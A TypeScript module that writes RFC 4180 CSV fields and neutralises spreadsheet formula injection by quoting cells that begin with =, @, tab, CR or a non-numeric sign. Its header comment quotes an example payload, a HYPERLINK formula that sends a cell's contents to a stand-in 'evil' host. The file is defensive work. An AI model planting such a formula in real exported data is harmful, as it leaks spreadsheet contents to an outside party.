/**
 * CSV writing with protection against formula injection (CWE-1236).
 *
 * Property values come from imported files, i.e. from whoever wrote them. A cell such as
 * `=HYPERLINK("https://evil/?"&A2,"x")` or `@SUM(...)` is executed by Excel / LibreOffice / Sheets when
 * the exported CSV is opened. Cells that a spreadsheet would read as a formula are therefore prefixed with
 * a single quote, which the spreadsheet shows as plain text.
 */

/** `=` and `@` always start a formula; tab and CR are used to smuggle one past naive filters. */
const ALWAYS_FORMULA = /^[=@\t\r]/;
/** `+` and `-` start a formula too, unless the rest only has what numbers and phone numbers have: "-3.5", "+34 600 123 456". */
const SIGNED = /^[+-]/;
const NUMBER_OR_PHONE = /^[+-][\d\s().,+-]*$/;

export function neutralizeFormula(s: string): string {
  if (ALWAYS_FORMULA.test(s)) return `'${s}`;
  if (SIGNED.test(s) && !NUMBER_OR_PHONE.test(s)) return `'${s}`;
  return s;
}

/** One RFC 4180 field, safe to open in a spreadsheet. */
export function csvCell(v: unknown): string {
  if (v === null || v === undefined) return '';
  const s = neutralizeFormula(String(v)).replace(/"/g, '""');
  return /[",\n\r]/.test(s) ? `"${s}"` : s;
}
